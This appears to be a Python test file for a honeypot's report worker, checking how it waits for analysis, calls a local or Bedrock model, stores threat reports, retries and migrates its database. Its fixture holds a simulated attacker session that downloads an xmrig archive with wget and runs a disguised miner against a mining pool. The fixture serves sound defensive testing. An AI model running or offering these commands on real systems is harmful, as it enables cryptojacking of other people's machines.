"""Report worker (step 5): waits for insights, asks the model once, always stores a
report (ok / partial / failed), retries an unreachable model for a while."""

import json
import os
import sqlite3
import sys
import tempfile
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "backend"))
sys.path.insert(0, os.path.join(ROOT, "tests"))

import db               # noqa: E402
import report_bedrock   # noqa: E402
import report_model     # noqa: E402
import report_worker    # noqa: E402
from test_report import good_answer, insight   # noqa: E402

MINER = [("cd /tmp", ""), ("nproc", "2"), ("wget http://203.0.113.45/x/xmrig.tar.gz", "saved"),
         ("./kworker -o pool.miner.example:3333 -u 4AdUndXHHZ6cfufTMvppY6JwXNouMBzSkbLYfpAV5Usx3skxNgYeYTRj5UzqtReoS44qo9mtmXCqY45DJ852K5Jv2684Rge", "")]
DANGERS = ["low", "low", "high", "critical"]


def store_session(conn, sid, commands=MINER, end="2026-12-12T10:05:00", analyzed=True):
    events = [
        {"type": "auth", "session_id": sid, "src_ip": "127.0.0.1", "src_port": 1, "timestamp": "2026-12-12T09:59:59",
         "username": "ubuntu", "password": "pw", "result": "ACCEPTED"},
        {"type": "session_start", "session_id": sid, "timestamp": "2026-12-12T10:00:00", "mode": "shell",
         "src_ip": "127.0.0.1", "src_port": 1, "username": "ubuntu"},
    ]
    for n, (cmd, resp) in enumerate(commands, start=1):
        events.append({"type": "command", "session_id": sid, "seq": n,
                       "timestamp": f"2026-12-12T10:00:{n:02d}", "command": cmd, "response": resp})
    if end:
        events.append({"type": "session_end", "session_id": sid, "session": {
            "session": {"start_time": "2026-12-12T10:00:00", "end_time": end,
                        "duration_seconds": 300, "command_count": len(commands)}}})
    for e in events:
        db.store_event(conn, e)
    if analyzed:
        for n in range(1, len(commands) + 1):
            db.save_insight(conn, sid, n, insight("discovery", DANGERS[(n - 1) % 4]))


class Clock:
    def __init__(self):
        self.t = 1000.0

    def __call__(self):
        return self.t


class Worker(unittest.TestCase):
    def setUp(self):
        self.conn = db.connect(":memory:")
        self.events = []
        self.clock = Clock()
        self.calls = 0
        self.answer = json.dumps(good_answer())

    def worker(self, url="http://127.0.0.1:9", generate=None, engine="local"):
        def fake(text, url=None):
            self.calls += 1
            return self.answer, {"model": "fake.gguf", "seconds": 1.0}
        return report_worker.ReportWorker(self.conn, publish=self.events.append, url=url,
                                          generate=generate or fake, clock=self.clock,
                                          insight_wait=60, model_wait=120, engine=engine)

    def stored(self, sid="s1"):
        return db.get_session(self.conn, sid)

    def test_model_answer_stored_ok(self):
        store_session(self.conn, "s1")
        self.assertEqual(self.worker().run_once(), 1)
        s = self.stored()
        self.assertEqual(s["report_status"], "ok")
        self.assertIn("## 4. Attack progression", s["report"])
        self.assertIn("**Intent:** Cryptomining", s["report"])
        self.assertEqual(s["report_info"]["model"], "fake.gguf")
        self.assertEqual(s["report_info"]["problems"], [])
        self.assertEqual(self.events, [{"type": "report", "session_id": "s1", "status": "ok"}])
        self.assertEqual(self.worker().run_once(), 0)                 # never written twice

    def test_partial_when_checks_drop_something(self):
        store_session(self.conn, "s1")
        a = good_answer()
        a["notes"] = ["Talked to 198.51.100.77."]
        self.answer = json.dumps(a)
        self.worker().run_once()
        s = self.stored()
        self.assertEqual(s["report_status"], "partial")
        self.assertEqual(len(s["report_info"]["problems"]), 1)

    def test_no_model_configured_writes_code_sections(self):
        store_session(self.conn, "s1")
        w = self.worker(url="")
        self.assertEqual(w.run_once(), 1)
        self.assertEqual(self.calls, 0)
        s = self.stored()
        self.assertEqual(s["report_status"], "failed")
        self.assertIn("## 6. Indicators of compromise", s["report"])
        self.assertIn("AEGIS_REPORT_URL", s["report"])
        self.assertIn("AEGIS_REPORT_URL", s["report_info"]["ai_note"])

    def test_waits_for_insights_then_gives_up_waiting(self):
        store_session(self.conn, "s1", analyzed=False)
        w = self.worker()
        self.assertEqual(w.run_once(), 0)
        self.clock.t += 30
        self.assertEqual(w.run_once(), 0)
        db.save_insight(self.conn, "s1", 1, insight())                # some arrive, not all
        self.clock.t += 31                                             # past insight_wait
        self.assertEqual(w.run_once(), 1)
        self.assertEqual(self.stored()["report_status"], "ok")

    def test_unreachable_model_retried_then_report_without_ai(self):
        store_session(self.conn, "s1")

        def down(text, url=None):
            self.calls += 1
            raise report_model.ModelUnavailable("connection refused")
        w = self.worker(generate=down)
        self.assertEqual(w.run_once(), 0)
        self.clock.t += 100
        self.assertEqual(w.run_once(), 0)
        self.assertIsNone(self.stored()["report_status"])
        self.clock.t += 30                                             # past model_wait
        self.assertEqual(w.run_once(), 1)
        s = self.stored()
        self.assertEqual(s["report_status"], "failed")
        self.assertIn("not reachable", s["report_info"]["ai_note"])
        self.assertEqual(self.calls, 3)

    def test_model_error_and_invalid_json(self):
        store_session(self.conn, "s1")
        store_session(self.conn, "s2", end="2026-12-12T10:06:00")

        def broken(text, url=None):
            raise report_model.ModelError("no answer in time")
        self.worker(generate=broken).run_once()
        self.assertIn("no answer in time", self.stored("s1")["report_info"]["ai_note"])
        self.assertEqual(self.stored("s2")["report_status"], "failed")

        self.conn.execute("UPDATE sessions SET report_status = NULL")
        self.answer = '{"summary": "cut'
        self.worker().run_once()
        s = self.stored("s1")
        self.assertEqual(s["report_status"], "failed")
        self.assertIn("not valid JSON", s["report_info"]["ai_note"])
        self.assertNotIn("cut", s["report"].split("## 1. Executive summary")[1].split("## 2.")[0])

    def test_order_and_skipped_sessions(self):
        store_session(self.conn, "old", end="2026-12-12T09:00:00")
        store_session(self.conn, "new", end="2026-12-12T11:00:00")
        store_session(self.conn, "live", end=None)
        db.store_event(self.conn, {"type": "auth", "session_id": "login-only", "src_ip": "127.0.0.1",
                                   "timestamp": "t", "username": "root", "password": "x", "result": "REJECTED"})
        self.assertEqual(db.sessions_needing_report(self.conn), ["new", "old"])
        self.worker().run_once()
        self.assertEqual([e["session_id"] for e in self.events], ["new", "old"])
        self.assertIsNone(self.stored("live")["report_status"])

    def test_crash_still_stores_something(self):
        store_session(self.conn, "s1")
        def bug(text, url=None):
            raise RuntimeError("unexpected")
        self.assertEqual(self.worker(generate=bug).run_once(), 1)
        s = self.stored()
        self.assertEqual(s["report_status"], "failed")
        self.assertIn("could not be built", s["report"])

    def test_bedrock_engine_stores_report_and_engine(self):
        store_session(self.conn, "s1")
        old = report_bedrock.MODEL
        report_bedrock.MODEL = "eu.anthropic.claude-haiku-5-5"
        try:
            def fake(session):                       # Claude gets the whole stored session
                self.calls += 1
                self.assertEqual([c["command"] for c in session["commands"]], [c for c, _ in MINER])
                self.assertEqual(session["commands"][2]["response"], "saved")
                return written, {"engine": "bedrock", "model": "eu.anthropic.claude-haiku-5-5",
                                 "input_tokens": 3000, "output_tokens": 900}
            written = "\n".join(["# Threat report: `s1`", "Fetched http://203.0.113.45/x/xmrig.tar.gz (#3)."]
                                + list(report_bedrock.SECTIONS))
            self.worker(url=None, generate=fake, engine="bedrock").run_once()
        finally:
            report_bedrock.MODEL = old
        s = self.stored()
        self.assertEqual(self.calls, 1)
        self.assertEqual(s["report_status"], "ok")
        self.assertIn("Fetched hxxp://203.0.113[.]45/x/xmrig.tar.gz (#3).", s["report"])   # as written, defanged
        self.assertEqual(s["report_info"]["engine"], "bedrock")
        self.assertEqual(s["report_info"]["model"], "eu.anthropic.claude-haiku-5-5")
        self.assertEqual(s["report_info"]["output_tokens"], 900)

    def test_bedrock_failure_falls_back_to_code_sections(self):
        store_session(self.conn, "s1")
        old = report_bedrock.MODEL
        report_bedrock.MODEL = "eu.anthropic.claude-haiku-5-5"
        try:
            def refused(session):
                raise report_model.ModelError("the model declined to write the report (refusal, cyber)")
            self.worker(url=None, generate=refused, engine="bedrock").run_once()
        finally:
            report_bedrock.MODEL = old
        s = self.stored()
        self.assertEqual(s["report_status"], "failed")
        self.assertIn("## 6. Indicators of compromise", s["report"])
        self.assertIn("refusal", s["report_info"]["ai_note"])

    def test_bedrock_engine_without_model_writes_code_sections(self):
        store_session(self.conn, "s1")
        old = report_bedrock.MODEL
        report_bedrock.MODEL = None
        try:
            self.worker(url=None, engine="bedrock").run_once()
        finally:
            report_bedrock.MODEL = old
        self.assertEqual(self.calls, 0)
        s = self.stored()
        self.assertEqual(s["report_status"], "failed")
        self.assertIn("AEGIS_BEDROCK_MODEL", s["report_info"]["ai_note"])

    def test_configured_engine(self):
        saved = (os.environ.get("AEGIS_REPORT_ENGINE"), report_bedrock.MODEL, report_model.REPORT_URL)
        try:
            os.environ.pop("AEGIS_REPORT_ENGINE", None)
            report_bedrock.MODEL, report_model.REPORT_URL = None, None
            self.assertEqual(report_worker.configured_engine(), "off")
            report_model.REPORT_URL = "http://127.0.0.1:8081"
            self.assertEqual(report_worker.configured_engine(), "local")
            report_bedrock.MODEL = "eu.anthropic.claude-sonnet-5-5"
            self.assertEqual(report_worker.configured_engine(), "bedrock")     # Bedrock is the main engine
            os.environ["AEGIS_REPORT_ENGINE"] = "local"
            self.assertEqual(report_worker.configured_engine(), "local")       # unless chosen explicitly
            os.environ["AEGIS_REPORT_ENGINE"] = "typo"
            self.assertEqual(report_worker.configured_engine(), "off")
        finally:
            if saved[0] is None:
                os.environ.pop("AEGIS_REPORT_ENGINE", None)
            else:
                os.environ["AEGIS_REPORT_ENGINE"] = saved[0]
            report_bedrock.MODEL, report_model.REPORT_URL = saved[1], saved[2]


class Migration(unittest.TestCase):
    def test_old_bedrock_report_moved_aside(self):
        path = os.path.join(tempfile.mkdtemp(), "old.db")
        old = sqlite3.connect(path)
        old.executescript("""CREATE TABLE sessions (session_id TEXT PRIMARY KEY, src_ip TEXT, src_port INTEGER,
            username TEXT, password TEXT, mode TEXT, start_time TEXT, end_time TEXT, duration_s INTEGER,
            command_count INTEGER, session_json TEXT, report_status TEXT, report TEXT, geo TEXT);
            INSERT INTO sessions (session_id, start_time, end_time, report_status, report)
            VALUES ('s1', 't0', 't1', 'failed', NULL), ('s2', 't0', 't1', 'ok', '# Bedrock');""")
        old.commit()
        old.close()
        conn = db.connect(path)
        rows = {r["session_id"]: tuple(r)[1:] for r in conn.execute(
            "SELECT session_id, report_status, report, bedrock_status, bedrock_report FROM sessions")}
        self.assertEqual(rows["s1"], (None, None, "failed", None))
        self.assertEqual(rows["s2"], (None, None, "ok", "# Bedrock"))
        self.assertEqual(sorted(db.sessions_needing_report(conn)), ["s1", "s2"])   # local reports to write
        conn.close()
        conn = db.connect(path)                                        # second start: nothing moves again
        self.assertEqual(conn.execute("SELECT bedrock_report FROM sessions WHERE session_id='s2'").fetchone()[0],
                         "# Bedrock")
        conn.close()



if __name__ == "__main__":
    unittest.main()
